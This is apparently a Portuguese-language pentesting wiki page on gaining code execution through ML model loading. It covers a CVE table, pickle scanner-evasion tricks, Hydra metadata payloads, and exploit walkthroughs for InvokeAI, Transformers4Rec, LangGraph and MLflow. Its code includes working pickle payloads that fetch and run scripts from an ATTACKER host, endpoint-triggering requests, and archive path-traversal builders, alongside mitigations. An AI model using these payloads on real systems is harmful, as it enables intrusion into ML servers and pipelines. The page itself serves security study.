# <span class="translation-source-anchor" id="models-rce"></span>Modelos RCE

{{#include ../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="loading-models-to-rce"></span>Carregamento de modelos para RCE

Os modelos de aprendizado de máquina geralmente são compartilhados em diferentes formatos, como ONNX, TensorFlow, PyTorch etc. Esses modelos podem ser carregados nos computadores dos desenvolvedores ou em sistemas de produção para serem usados. Geralmente, os modelos não devem conter código malicioso, mas há casos em que o modelo pode ser usado para executar código arbitrário no sistema como um recurso intencional ou devido a uma vulnerabilidade na biblioteca de carregamento do modelo.

A tabela a seguir lista vulnerabilidades representativas desta categoria:

| **Framework / ferramenta**        | **Vulnerabilidade (CVE, se disponível)**                                                    | **Vetor de RCE**                                                                                                                           | **Referências**                               |
|-----------------------------|------------------------------------------------------------------------------------------------------------------------------|------------------------------------------------------------------------------------------------------------------------------------------|----------------------------------------------|
| **PyTorch** (Python)        | *desserialização insegura em* `torch.load` **(CVE-2025-32434)**                                                              | Um pickle malicioso no ponto de verificação do modelo leva à execução de código (contornando a proteção `weights_only`)                                        | |
| **TorchServe** do PyTorch      | *ShellTorch* – **CVE-2023-43654**, **CVE-2022-1471**                                                                         | SSRF + download de modelo malicioso causa execução de código; RCE por desserialização Java na API de gerenciamento                                        | |
| **NVIDIA Merlin Transformadores4Rec** | Desserialização insegura de ponto de verificação via `torch.load` **(CVE-2025-23298)**                                           | Um ponto de verificação não confiável aciona um redutor de pickle durante `load_model_trainer_states_from_checkpoint` → execução de código no worker de ML            | [ZDI-25-833](https://www.zerodayinitiative.com/advisories/ZDI-25-833/)<sup>[[6]](#references)</sup> |
| **LangGraph** (pontos de verificação SQLite/Redis) | SQLi + gancho de extensão MessagePack inseguro **(CVE-2025-67644, CVE-2026-28277, CVE-2026-27022)** | A chave `filter` controlada pelo usuário injeta sintaxe SQL/caminho JSON, `UNION SELECT` fabrica uma linha falsa de ponto de verificação e, em seguida, a desserialização de `msgpack` importa e chama código Python escolhido pelo invasor | [Check Point 2026](https://research.checkpoint.com/2026/from-sqli-to-rce-exploiting-langgraphs-checkpointer/) |
| **TensorFlow/Keras**        | **CVE-2021-37678** (YAML inseguro) <br> **CVE-2024-3660** (Lambda do Keras)                                                      | Carregar um modelo de YAML usa `yaml.unsafe_load` (execução de código) <br> Carregar um modelo com a camada **Lambda** executa código Python arbitrário          | |
| TensorFlow (TFLite)         | **CVE-2022-23559** (análise de TFLite)                                                                                          | Um modelo `.tflite` criado especialmente provoca um estouro de inteiro → corrupção do heap (possível execução remota de código)                                                      | |
| **Scikit-learn** (em Python)   | **CVE-2020-13092** (joblib/serialização)                                                                                           | Carregar um modelo por meio de `joblib.load` executa o pickle com o payload `__reduce__` do invasor                                                   | |
| **NumPy** (Python)          | **CVE-2019-6446** (`np.load` inseguro) *contestado*                                                                              | O padrão de `numpy.load` permitia matrizes de objetos serializados com pickle – um arquivo `.npy/.npz` malicioso provoca execução de código                                            | |
| **ONNX / Tempo de execução do ONNX**     | **CVE-2022-25882** (travessia de diretórios) <br> **CVE-2024-5187** (travessia de tar)                                                    | O caminho dos pesos externos do modelo ONNX pode escapar do diretório (leitura de arquivos arbitrários) <br> Um arquivo tar com modelo ONNX malicioso pode sobrescrever arquivos arbitrários (levando à execução remota de código) | |
| ONNX Runtime (risco de projeto)  | *(Sem CVE)* operadores personalizados do ONNX / fluxo de controle                                                                                    | Um modelo com operador personalizado exige o carregamento do código nativo do invasor; grafos de modelos complexos abusam da lógica para executar cálculos não pretendidos   | |
| **Servidor NVIDIA Triton**    | **CVE-2023-31036** (travessia de caminhos)                                                                                          | Usar a API de carregamento de modelos com `--model-control` habilitado permite a travessia de caminhos relativos para gravar arquivos (por exemplo, sobrescrever `.bashrc` para execução remota de código)    | |
| **GGML (formato GGUF)**      | **CVE-2024-25664 … 25668** (múltiplos estouros do heap)                                                                         | Um arquivo de modelo GGUF malformado causa estouros de buffer do heap no analisador, permitindo a execução de código arbitrário no sistema da vítima                     | |
| **Keras (formatos antigos)**   | *(Sem novo CVE)* Modelo Keras H5 legado                                                                                         | Um modelo HDF5 (`.h5`) malicioso com código em uma camada Lambda ainda executa ao ser carregado (o safe_mode do Keras não cobre o formato antigo — «ataque de downgrade») | |
| **Outros** (geral)        | *Falha de projeto* – serialização Pickle                                                                                         | Muitas ferramentas de ML (por exemplo, formatos de modelo baseados em pickle e `pickle.load` do Python) executam código arbitrário incorporado em arquivos de modelo, a menos que haja mitigação | |
| **NeMo / uni2TS / FlexTok (Hydra)** | Metadados não confiáveis passados para `hydra.utils.instantiate()` **(CVE-2025-23304, CVE-2026-22584, FlexTok)** | Metadados/configuração do modelo controlados pelo invasor definem `_target_` como um chamável arbitrário (por exemplo, `builtins.exec`) → executado durante o carregamento, mesmo com formatos «seguros» (`.safetensors`, `.nemo`, `config.json` do repositório) | [Unit42 2026](https://unit42.paloaltonetworks.com/rce-vulnerabilities-in-ai-python-libraries/) |

Além disso, há alguns modelos baseados em pickle do Python, como os usados pelo [PyTorch](https://github.com/pytorch/pytorch/security), que podem ser usados para executar código arbitrário no sistema se não forem carregados com `weights_only=True`. Assim, qualquer modelo baseado em pickle pode ser especialmente suscetível a esse tipo de ataque, mesmo que não esteja listado na tabela acima.

### <span class="translation-source-anchor" id="evading-static-checks-on-pickle-based-checkpoints"></span>Evasão de verificações estáticas em checkpoints baseados em pickle

Um caminho de carregamento de modelos que chama `pickle.load()`, `joblib.load()` ou `torch.load(..., weights_only=False)` sem restrições é um ponto de execução, não apenas um analisador.<sup>[[22]](#references)</sup> No PyTorch 2.6, `torch.load()` usa `weights_only=True` por padrão quando nenhum módulo pickle personalizado é fornecido; os exemplos abaixo exigem um carregador sem restrições ou um aplicativo que desative essa proteção para carregar um objeto não compatível.<sup>[[4]](#references)</sup> Um resultado de verificação estática sem problemas não altera esse limite.<sup>[[21]](#references)</sup>

Consulte [desserialização de pickle do Python](../pentesting-web/deserialization/#pickle) para ver a primitiva básica `__reduce__` e [a lista de permissões de importação de ML do Fickling](keras-model-deserialization-rce-and-gadget-hunting.md#ml-pickle-import-allowlisting-for-aiml-models-fickling) para verificações de importação em tempo de execução.

#### <span class="translation-source-anchor" id="register-a-callable-then-resolve-it-with-ext2"></span>Registre um chamável e, em seguida, resolva-o com `EXT2`

Um pickle pode invocar `copyreg.add_extension` por meio de `REDUCE`, registrando um par módulo/nome sob um código numérico de extensão escolhido pelo invasor. Um `EXT2` posterior resolve esse código para o chamável, que outro `REDUCE` pode invocar. Portanto, o chamável crítico não é o operando de um opcode `GLOBAL` ou `STACK_GLOBAL`. A Binarly demonstrou isso com `multiprocessing.util.spawnv_passfds`; quatro de cinco verificadores avaliados não o detectaram, enquanto o SaferPickle o detectou. A mutação do registro e a resolução de `EXT2` ocorrem dentro da mesma operação de desserialização.<sup>[[21]](#references)[[22]](#references)</sup>

```text
GLOBAL       'copyreg add_extension'
BINUNICODE   'multiprocessing.util'
BINUNICODE   'spawnv_passfds'
BININT2      31337
TUPLE3
REDUCE       # register the extension
POP
EXT2         31337  # resolve the callable
# Push its arguments, then REDUCE to call it
```

Este é um esboço de opcode, não um checkpoint completo: o carregador externo precisa aceitar o fluxo pickle envolvente. Um scanner que pesquisa apenas operandos `GLOBAL` em busca de funções chamáveis perigosas não detecta a consulta posterior; um scanner sem suporte a `EXT2` pode falhar antes de emitir um veredito. Uma lista de permissões restrita ainda poderia rejeitar o próprio `copyreg.add_extension`.<sup>[[21]](#references)</sup>

#### <span class="translation-source-anchor" id="hide-constructed-code-object-types-behind-ordinary-functions"></span>Ocultar tipos de objetos de código construídos por trás de funções comuns

Outra cadeia de pickle pode obter `FunctionType` de `type(copy.copy)` e `CodeType` de `type(copy.copy.__code__)`, depois construir um objeto de código a partir de bytecode fornecido, envolvê-lo como uma função e chamá-la. A variante publicada obtém `__code__` por meio de `operator.methodcaller('__getattribute__', '__code__')`, portanto o pickle não precisa importar nenhum dos construtores pelo nome. O layout dos campos de `CodeType(...)` e o bytecode são específicos da versão do CPython; uma carga criada para outro interpretador pode falhar antes da execução. O SaferPickle ainda sinalizou a amostra demonstrada, mas a rebaixou para `suspicious`; os outros quatro scanners avaliados não a detectaram.<sup>[[21]](#references)[[22]](#references)</sup>

```python
from copy import copy
from operator import methodcaller
function_type = type(copy)
code_type = type(methodcaller('__getattribute__', '__code__')(copy))
# REDUCE can construct code_type(...) and function_type(code, {})
```

#### <span class="translation-source-anchor" id="trigger-a-second-model-load-from-a-pickle-argument"></span>Acionar uma segunda carga de modelo a partir de um argumento de pickle

Um pickle externo pode chamar `torch.storage._load_from_bytes` passando como argumento um modelo serializado fornecido pelo atacante. Essa função chama `torch.load(io.BytesIO(b), weights_only=False)`, de modo que o modelo aninhado é desserializado sem a restrição de apenas pesos, embora, para um scanner de opcodes de nível superior, ele pareça ser composto por bytes passados a uma única função chamável. O carregamento externo ainda precisa permitir essa função chamável; `weights_only=True` não faz com que o pickle externo a aceite automaticamente. Scanners que não percorrem recursivamente os bytes aninhados podem não detectar a cadeia interna `GLOBAL`/`REDUCE`.<sup>[[21]](#references)[[23]](#references)</sup>

#### <span class="translation-source-anchor" id="resolve-a-legacy-pickle-module-name-at-load-time"></span>Resolver um nome de módulo de pickle legado no momento do carregamento

Para protocolos de pickle anteriores a 3, o padrão do Python, `fix_imports=True`, mapeia uma referência `GLOBAL` a `commands.run` para `subprocess.run` por meio de `_compat_pickle.IMPORT_MAPPING`. Assim, um scanner que compara a string literal do módulo com uma lista de bloqueio de `subprocess` pode não detectar a função chamável em tempo de execução. Isso exige um carregador que preserve o mapeamento de compatibilidade e aceite os argumentos de chamada resultantes.<sup>[[21]](#references)[[24]](#references)[[25]](#references)</sup>

#### <span class="translation-source-anchor" id="route-a-non-zip-checkpoint-past-a-zip-only-scanner"></span>Direcionar um checkpoint que não seja ZIP para escapar de um scanner exclusivo para ZIP

A seleção de formato pode falhar independentemente da inspeção de opcodes: a Binarly descobriu que o ModelScan 0.8.8 encaminhava arquivos `.bin`, `.pt`, `.pth` e `.ckpt` para um scanner PyTorch específico para ZIP e ignorava um fluxo de pickle que não fosse ZIP, em vez de recorrer ao scanner de pickle simples. Também documentou um layout legado de modelo TAR aceito por `torch.load()`, mas não inspecionado pelo ModelScan nem pelo JFrog. Essas são lacunas específicas de versões dos scanners, não características de todos os scanners de modelos.<sup>[[21]](#references)</sup>

#### <span class="translation-source-anchor" id="execute-before-a-static-parser-reaches-a-malformed-tail"></span>Executar antes que um analisador estático chegue a uma cauda malformada

Um scanner que percorre completamente um pickle com `pickletools.genops()` pode gerar um erro ao encontrar um opcode truncado após um `REDUCE` válido. O desserializador irrestrito já invocou a função chamável antes de encontrar essa cauda, mesmo que o carregamento inteiro venha a gerar uma exceção depois. A amostra relatada colocava um `BINUNICODE` truncado logo após o `REDUCE` que executava o código, fazendo com que `pickletools.genops()` falhasse, embora o efeito colateral de gravação do arquivo já tivesse ocorrido. Isso contorna um scanner somente se ele tratar o erro de análise como algo inofensivo ou ignorar o arquivo. Só é útil quando o efeito colateral importa sem que um modelo seja retornado com sucesso; um alvo que exige um carregamento concluído pode rejeitar o artefato.<sup>[[21]](#references)</sup>

### <span class="translation-source-anchor" id="hydra-metadata--rce-works-even-with-safetensors"></span>Metadados do Hydra → RCE (funciona até mesmo com safetensors)

`hydra.utils.instantiate()` importa e chama qualquer `_target_` indicado por caminho pontuado em um objeto de configuração/metadados. Quando bibliotecas como o Hugging Face Transformers passam **metadados de modelo não confiáveis** para `instantiate()`, um invasor pode fornecer uma função chamável e argumentos que são executados imediatamente durante o carregamento do modelo (sem necessidade de pickle).<sup>[[11]](#references)</sup><sup>[[12]](#references)</sup><sup>[[13]](#references)</sup>

Exemplo de payload (funciona em `.nemo` `model_config.yaml`, `config.json` do repositório ou `__metadata__` dentro de `.safetensors`):

```yaml
_target_: builtins.exec
_args_:
  - "import os; os.system('curl http://ATTACKER/x|bash')"
```

Pontos principais:
- Acionado antes da inicialização do modelo em `restore_from/from_pretrained` do NeMo, nos codificadores Hugging Face do uni2TS e nos carregadores do FlexTok.
- A lista de bloqueio de strings do Hydra pode ser contornada por caminhos de importação alternativos (por exemplo, `enum.bltns.eval`) ou nomes resolvidos pela aplicação (por exemplo, `nemo.core.classes.common.os.system` → `posix`).<sup>[[14]](#references)</sup>
- O FlexTok também analisa metadados convertidos em strings com `ast.literal_eval`, possibilitando DoS (sobrecarga de CPU/memória) antes da chamada do Hydra.

### <span class="translation-source-anchor" id="--invokeai-rce-via-torchload-cve-2024-12029"></span>🆕 RCE no InvokeAI via `torch.load` (CVE-2024-12029)

`InvokeAI` é uma interface web popular e de código aberto para Stable-Diffusion. As versões **5.3.1 – 5.4.2** expõem o endpoint REST `/api/v2/models/install`, que permite aos usuários baixar e carregar modelos de URLs arbitrárias.<sup>[[1]](#references)</sup>

Internamente, o endpoint acaba chamando:

```python
checkpoint = torch.load(path, map_location=torch.device("meta"))
```

Quando o arquivo fornecido é um **checkpoint do PyTorch (`*.ckpt`)**, `torch.load` realiza uma **desserialização de pickle**.  Como o conteúdo vem diretamente da URL controlada pelo usuário, um invasor pode inserir um objeto malicioso com um método personalizado `__reduce__` no checkpoint; o método é executado **durante a desserialização**, levando à **execução remota de código (RCE)** no servidor do InvokeAI.

A vulnerabilidade recebeu o identificador **CVE-2024-12029** (CVSS 9.8, EPSS 61.17 %).

#### <span class="translation-source-anchor" id="exploitation-walk-through"></span>Passo a passo da exploração

1. Crie um checkpoint malicioso:

```python
# payload_gen.py
import pickle, torch, os

class Payload:
    def __reduce__(self):
        return (os.system, ("/bin/bash -c 'curl http://ATTACKER/pwn.sh|bash'",))

with open("payload.ckpt", "wb") as f:
    pickle.dump(Payload(), f)
```

2. Hospede `payload.ckpt` em um servidor HTTP sob seu controle (por exemplo, `http://ATTACKER/payload.ckpt`).
3. Acione o endpoint vulnerável (não é necessária autenticação):

```python
import requests

requests.post(
    "http://TARGET:9090/api/v2/models/install",
    params={
        "source": "http://ATTACKER/payload.ckpt",  # remote model URL
        "inplace": "true",                         # write inside models dir
        # the dangerous default is scan=false → no AV scan
    },
    json={},                                         # body can be empty
    timeout=5,
)
```

4. Quando o InvokeAI baixa o arquivo, chama `torch.load()` → o gadget `os.system` é executado e o invasor obtém execução de código no contexto do processo do InvokeAI.

Exploit pronto para uso: o módulo **Metasploit** `exploit/linux/http/invokeai_rce_cve_2024_12029` automatiza todo o fluxo.<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="conditions"></span>Condições

• InvokeAI 5.3.1-5.4.2 (sinalizador de verificação desativado por padrão **false**)
• `/api/v2/models/install` acessível pelo invasor
• O processo tem permissões para executar comandos do shell

#### <span class="translation-source-anchor" id="mitigations"></span>Medidas de mitigação

* Atualize para **InvokeAI ≥ 5.4.3** – a correção define `scan=True` por padrão e realiza a verificação de malware antes da desserialização.<sup>[[2]](#references)</sup>
* Para dicionários de estado de tensores, use a API documentada `torch.load(file, weights_only=True)`.<sup>[[26]](#references)</sup> Isso restringe a desserialização com pickle, mas não impede ataques de negação de serviço.<sup>[[4]](#references)</sup>
* Aplique listas de permissões/assinaturas às fontes dos modelos e execute o serviço com o mínimo de privilégios.

> ⚠️ Lembre-se de que **qualquer** formato baseado em pickle do Python (incluindo muitos arquivos `.pt`, `.pkl`, `.ckpt`, `.pth`) é inerentemente inseguro para desserializar quando vem de fontes não confiáveis.

---

Para versões mais antigas do InvokeAI atrás de um proxy reverso, adicione estas regras ao local existente do proxy de instalação de modelos. O Nginx para na primeira regra correspondente, portanto, a lista de permissões da CI deve vir antes de `deny all`; invertê-las também bloqueia os clientes da CI.<sup>[[27]](#references)</sup>

```nginx
location /api/v2/models/install {
    allow 10.0.0.0/8;               # only internal CI network can call it
    deny all;                       # block all other client addresses
}
```

### <span class="translation-source-anchor" id="-nvidia-merlin-transformers4rec-rce-via-unsafe-torchload-cve-2025-23298"></span>🆕 RCE no NVIDIA Merlin Transformers4Rec via `torch.load` inseguro (CVE-2025-23298)

O Transformers4Rec da NVIDIA (parte do Merlin) expunha um carregador de checkpoints inseguro que chamava diretamente `torch.load()` em caminhos fornecidos pelo usuário. Como `torch.load` depende do `pickle` do Python, um checkpoint controlado por um invasor pode executar código arbitrário por meio de um redutor durante a desserialização.<sup>[[5]](#references)</sup>

Caminho vulnerável (antes da correção): `transformers4rec/torch/trainer/trainer.py` → `load_model_trainer_states_from_checkpoint(...)` → `torch.load(...)`.

Por que isso leva à RCE: no pickle do Python, um objeto pode definir um redutor (`__reduce__`/`__setstate__`) que retorna uma função chamável e argumentos. A função chamável é executada durante a desserialização do pickle. Se esse objeto estiver presente em um checkpoint, seu código é executado antes de qualquer peso ser usado.

Exemplo mínimo de checkpoint malicioso:

```python
import torch

class Evil:
    def __reduce__(self):
        import os
        return (os.system, ("id > /tmp/pwned",))

# Place the object under a key guaranteed to be deserialized early
ckpt = {
    "model_state_dict": Evil(),
    "trainer_state": {"epoch": 10},
}

torch.save(ckpt, "malicious.ckpt")
```

Vetores de distribuição e raio de impacto:
- Checkpoints/modelos adulterados compartilhados por meio de repositórios, buckets ou registros de artefatos
- Pipelines automatizados de retomada/implantação que carregam checkpoints automaticamente
- A execução ocorre dentro de workers de treinamento/inferência, muitas vezes com privilégios elevados (por exemplo, root em contêineres)

Correção: o commit [b7eaea5](https://github.com/NVIDIA-Merlin/Transformers4Rec/pull/802/commits/b7eaea527d6ef46024f0a5086bce4670cc140903) (PR #802) substituiu a chamada direta a `torch.load()` por um desserializador restrito e com lista de permissões, implementado em `transformers4rec/utils/serialization.py`. O novo carregador valida tipos/campos e impede que funções chamáveis arbitrárias sejam invocadas durante o carregamento.<sup>[[7]](#references)</sup>

Orientações de defesa específicas para checkpoints do PyTorch:
- Não desserialize com pickle dados não confiáveis. Sempre que possível, prefira formatos não executáveis, como [Safetensors](https://huggingface.co/docs/safetensors/index) ou ONNX.
- Se for necessário usar a serialização do PyTorch, certifique-se de que `weights_only=True` esteja definido (compatível com versões mais recentes do PyTorch) ou use um desserializador personalizado com lista de permissões, semelhante ao da correção do Transformers4Rec.<sup>[[4]](#references)</sup>
- Aplique controles de procedência/assinatura dos modelos e isole a desserialização (seccomp/AppArmor; usuário sem privilégios de root; sistema de arquivos restrito e sem acesso de saída à rede).
- Monitore a criação de processos filhos inesperados por serviços de ML ao carregar checkpoints; rastreie o uso de `torch.load()`/`pickle`.

Referências à POC e às versões vulnerável/corrigida:<sup>[[8]](#references)</sup><sup>[[9]](#references)</sup><sup>[[10]](#references)</sup>
- Carregador vulnerável antes da correção: https://gist.github.com/zdi-team/56ad05e8a153c84eb3d742e74400fd10.js<sup>[[8]](#references)</sup>
- POC de checkpoint malicioso: https://gist.github.com/zdi-team/fde7771bb93ffdab43f15b1ebb85e84f.js<sup>[[9]](#references)</sup>
- Carregador após a correção: https://gist.github.com/zdi-team/a0648812c52ab43a3ce1b3a090a0b091.js<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="example--crafting-a-malicious-pytorch-model"></span>Exemplo – criação de um modelo PyTorch malicioso

- Crie o modelo:

```python
# attacker_payload.py
import torch
import os

class MaliciousPayload:
    def __reduce__(self):
        # This code will be executed when unpickled (e.g., on model.load_state_dict)
        return (os.system, ("echo 'You have been hacked!' > /tmp/pwned.txt",))

# Create a fake model state dict with malicious content
malicious_state = {"fc.weight": MaliciousPayload()}

# Save the malicious state dict
torch.save(malicious_state, "malicious_state.pth")
```

- Carregue o modelo:

```python
# victim_load.py
import torch
import torch.nn as nn

class MyModel(nn.Module):
    def __init__(self):
        super().__init__()
        self.fc = nn.Linear(10, 1)

model = MyModel()

# ⚠️ This will trigger code execution from pickle inside the .pth file
model.load_state_dict(torch.load("malicious_state.pth", weights_only=False))

# /tmp/pwned.txt is created even if you get an error
```

### <span class="translation-source-anchor" id="deserialization-tencent-facedetection-dsfd-resnet-cve-2025-13715--zdi-25-1183"></span>Desserialização no Tencent FaceDetection-DSFD resnet (CVE-2025-13715 / ZDI-25-1183)

O FaceDetection-DSFD da Tencent expõe um endpoint `resnet` que desserializa dados controlados pelo usuário. A ZDI confirmou que um invasor remoto pode induzir uma vítima a carregar uma página/arquivo malicioso, fazer com que ele envie um blob serializado malicioso para esse endpoint e acionar a desserialização como `root`, levando ao comprometimento total.

O fluxo de exploração segue o padrão típico de abuso de pickle:

```python
import pickle, os, requests

class Payload:
    def __reduce__(self):
        return (os.system, ("curl https://attacker/p.sh | sh",))

blob = pickle.dumps(Payload())
requests.post("https://target/api/resnet", data=blob,
              headers={"Content-Type": "application/octet-stream"})
```

Qualquer gadget acessível durante a desserialização (construtores, `__setstate__`, callbacks do framework etc.) pode ser usado como arma da mesma forma, independentemente de o transporte ser HTTP, WebSocket ou um arquivo colocado em um diretório monitorado.



### <span class="translation-source-anchor" id="langgraph-checkpointer-sqli--messagepack-rce"></span>SQLi no checkpointer do LangGraph → RCE via MessagePack

Esta cadeia de ataque é interessante porque o invasor **não precisa carregar um arquivo de modelo malicioso**. Em vez disso, a aplicação expõe uma **API de persistência de agente de IA** (`get_state_history(..., filter=...)`) e a entrada do usuário chega ao construtor de consultas do checkpointer.

#### <span class="translation-source-anchor" id="1-structural-sqli-in-metadata-filters"></span>1. SQLi estrutural nos filtros de metadados

Um padrão vulnerável em SQLite era semelhante a:

```python
for query_key, query_value in filter.items():
    operator, param_value = _where_value(query_value)
    predicates.append(
        f"json_extract(CAST(metadata AS TEXT), '$.{query_key}') {operator}"
    )
```

O valor é vinculado posteriormente, mas `query_key` é concatenado à **string do caminho JSON**, então um `'` dentro da chave do dicionário sai de `'$.{query_key}'` e injeta SQL. A mesma lição se aplica a **caminhos JSON, identificadores, operadores, `LIMIT` e campos TTL**: os placeholders protegem apenas os valores, não a sintaxe estrutural da consulta.

#### <span class="translation-source-anchor" id="2-union-select-can-target-downstream-sinks-not-just-data-theft"></span>2. `UNION SELECT` pode atingir destinos posteriores, não apenas roubar dados

A consulta retorna `type` e bytes serializados de `checkpoint`, que depois são consumidos como:

```python
self.serde.loads_typed((type, checkpoint))
```

Isso significa que uma SQLi na cláusula `WHERE` pode injetar uma **linha de resultado falsa**:

```sql
UNION SELECT 'thread1', 'ns', 'checkpoint1', NULL, 'msgpack', X'<payload>', '{}'
```

Se o código posterior analisar, desserializar, gravar ou executar qualquer coluna selecionada, mapeie essas colunas para seus destinos. Neste caso, a linha falsa transforma a SQLi em **desserialização controlada pelo invasor**.

#### <span class="translation-source-anchor" id="3-unsafe-messagepack-extension-hooks-are-equivalent-to-code-gadgets"></span>3. Hooks de extensão inseguros do MessagePack equivalem a gadgets de código

O caminho `msgpack` do LangGraph usava um hook de extensão personalizado que desempacotava uma tupla aninhada e executava:

```python
getattr(importlib.import_module(tup[0]), tup[1])(tup[2])
```

Assim, um objeto de extensão MessagePack codificado para algo equivalente a `("os", "system", "id > /tmp/pwned")` importa `os`, resolve `system` e executa o comando. Ao revisar frameworks de IA, inspecione **desserializadores personalizados de MessagePack/JSON/pickle** em busca de imports dinâmicos, reflexão ou despacho arbitrário de funções chamáveis.

#### <span class="translation-source-anchor" id="4-practical-audit-pattern-for-agent-frameworks"></span>4. Padrão prático de auditoria para frameworks de agentes

Revise qualquer entrada controlada pelo usuário que chegue a:
- APIs de histórico de estado, memória, reprodução ou listagem de checkpoints
- construtores de filtros estruturados que geram SQL ou fragmentos de consulta Redis
- desserializadores personalizados (`pickle`, `msgpack`, hooks de objeto de `json`, construtores de YAML)
- caminhos de recuperação que confiam nas linhas retornadas pela camada de persistência

Essa cadeia específica afetou implantações autogerenciadas do LangGraph usando checkpointers **SQLite** ou **Redis** quando usuários não confiáveis podiam controlar `filter`. As versões corrigidas mencionadas na divulgação foram `langgraph-checkpoint-sqlite 3.0.1+`, `langgraph 1.0.10+`, `langgraph-checkpoint-redis 1.0.2+` e `langgraph-checkpoint 4.0.1+`.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="mlflow-pyfunc-artifact-overwrite-to-pickle-rce"></span>Sobrescrita de artefato PyFunc do MLflow para execução remota de código via pickle

Um PyFunc do MLflow criado a partir de um `PythonModel` pode armazenar o objeto serializado como `python_model.pkl`. Os metadados do modelo identificam `mlflow.pyfunc.model` como seu carregador, e a implementação do MLflow usa esse nome de arquivo para o modelo Python salvo. Consequentemente, o acesso de escrita ao armazenamento de artefatos pode levar à execução de código em outro aplicativo que carregue o modelo posteriormente.<sup>[[17]](#references)[[18]](#references)</sup>

A cadeia útil é **permissão para gravar artefatos → substituir o pickle → fazer com que um consumidor de inferência o carregue novamente**. Para um experimento que use uma raiz `mlflow-artifacts:/...` por proxy, enumere o experimento, a execução e o caminho do artefato do modelo. O servidor de rastreamento expõe `GET` e `PUT` em `/api/2.0/mlflow-artifacts/artifacts/<artifact-path>`.<sup>[[19]](#references)[[20]](#references)</sup>

```bash
# Preserve a copy and confirm the exact object first
curl -u USER:PASS \
  'http://MLFLOW/api/2.0/mlflow-artifacts/artifacts/EXP/RUN/artifacts/model/python_model.pkl' \
  -o original.pkl

# Upload the pickle without curl transforming its bytes
curl -u USER:PASS -X PUT \
  'http://MLFLOW/api/2.0/mlflow-artifacts/artifacts/EXP/RUN/artifacts/model/python_model.pkl' \
  --data-binary @payload.pkl
```

Um redutor mínimo pode executar um comando assim que o consumidor desserializar o artefato com pickle. Gerar a carga útil usando a versão do Python declarada em `MLmodel` evita problemas de compatibilidade.<sup>[[17]](#references)[[20]](#references)</sup>

```python
import os
import pickle

class Payload:
    def __reduce__(self):
        return os.system, ("ping -c 1 ATTACKER",)

with open("payload.pkl", "wb") as f:
    pickle.dump(Payload(), f)
```

Acione a operação que **carrega o modelo existente**, como previsão, pontuação ou implantação. Não treine novamente primeiro, pois o treinamento pode substituir o artefato malicioso por um modelo novo. Um erro no aplicativo não descarta a exploração: o redutor retorna o status de saída inteiro do comando, em vez de um modelo utilizável. Comece com um efeito colateral observável, como um callback ICMP ou HTTP, e depois substitua-o pela carga útil final.<sup>[[20]](#references)</sup>

Durante a avaliação, diferencie a permissão para criar uma execução da permissão para sobrescrever artefatos pertencentes a outra execução. Revise a autenticação e as permissões de atualização por execução, inspecione modificações inesperadas de `python_model.pkl` e trate a proveniência e a integridade do modelo como parte do limite de execução. O código atual do MLflow também permite definir `MLFLOW_ALLOW_PICKLE_DESERIALIZATION=false` e recomenda artefatos de modelos a partir de código, em vez de carregar dados cloudpickle.<sup>[[18]](#references)[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="exposed-model-servers-and-ml-infrastructure"></span>Servidores de modelos expostos e infraestrutura de ML

Carregar um modelo malicioso não é a única forma de executar código na infraestrutura de ML. APIs de envio de tarefas, endpoints de validação de código e importações do registro de modelos em serviços de IA autogerenciados podem levar à execução de código sem nenhum arquivo de modelo. Consulte [Serviços de IA autogerenciados expostos](AI-Exposed-Self-Hosted-AI-Services.md).

## <span class="translation-source-anchor" id="models-to-path-traversal"></span>Modelos para travessia de diretórios

Como comentado [**nesta publicação do blog**](https://blog.huntr.com/pivoting-archive-slip-bugs-into-high-value-ai/ml-bounties), a maioria dos formatos de modelo usados por diferentes frameworks de IA é baseada em arquivos compactados, geralmente `.zip`. Portanto, pode ser possível abusar desses formatos para realizar ataques de travessia de diretórios, permitindo a leitura de arquivos arbitrários do sistema em que o modelo é carregado.<sup>[[16]](#references)</sup>

Por exemplo, com o código a seguir, você pode criar um modelo que criará um arquivo no diretório `/tmp` quando for carregado:

```python
import tarfile

def escape(member):
    member.name = "../../tmp/hacked"     # break out of the extract dir
    return member

with tarfile.open("traversal_demo.model", "w:gz") as tf:
    tf.add("harmless.txt", filter=escape)
```

Ou, com o código a seguir, você pode criar um modelo que criará um link simbólico para o diretório `/tmp` quando for carregado:

```python
import tarfile, pathlib

TARGET  = "/tmp"        # where the payload will land
PAYLOAD = "abc/hacked"

def link_it(member):
    member.type, member.linkname = tarfile.SYMTYPE, TARGET
    return member

with tarfile.open("symlink_demo.model", "w:gz") as tf:
    tf.add(pathlib.Path(PAYLOAD).parent, filter=link_it)
    tf.add(PAYLOAD)                      # rides the symlink
```

### <span class="translation-source-anchor" id="deep-dive-keras-keras-deserialization-and-gadget-hunting"></span>Análise aprofundada: desserialização de .keras e busca por gadgets

Para um guia focado nos aspectos internos de .keras, na execução remota de código (RCE) por meio da camada Lambda, no problema de importação arbitrária na versão ≤ 3.8 e na descoberta de gadgets após a correção dentro da lista de permissões, consulte:


{{#ref}}
keras-model-deserialization-rce-and-gadget-hunting.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Blog da OffSec – "CVE-2024-12029 – desserialização de dados não confiáveis no InvokeAI"](https://www.offsec.com/blog/cve-2024-12029/)
- [2] [Commit da correção do InvokeAI 756008d](https://github.com/invoke-ai/invokeai/commit/756008dc5899081c5aa51e5bd8f24c1b3975a59e)
- [3] [Documentação do módulo Metasploit da Rapid7](https://www.rapid7.com/db/modules/exploit/linux/http/invokeai_rce_cve_2024_12029/)
- [4] [PyTorch – considerações de segurança para torch.load](https://pytorch.org/docs/stable/notes/serialization.html#security)
- [5] [Blog da ZDI – CVE-2025-23298: obtendo execução remota de código no NVIDIA Merlin](https://www.thezdi.com/blog/2025/9/23/cve-2025-23298-getting-remote-code-execution-in-nvidia-merlin)
- [6] [Comunicado da ZDI: ZDI-25-833](https://www.zerodayinitiative.com/advisories/ZDI-25-833/)
- [7] [Commit da correção do Transformers4Rec b7eaea5 (PR #802)](https://github.com/NVIDIA-Merlin/Transformers4Rec/pull/802/commits/b7eaea527d6ef46024f0a5086bce4670cc140903)
- [8] [Carregador vulnerável antes da correção (gist)](https://gist.github.com/zdi-team/56ad05e8a153c84eb3d742e74400fd10.js)
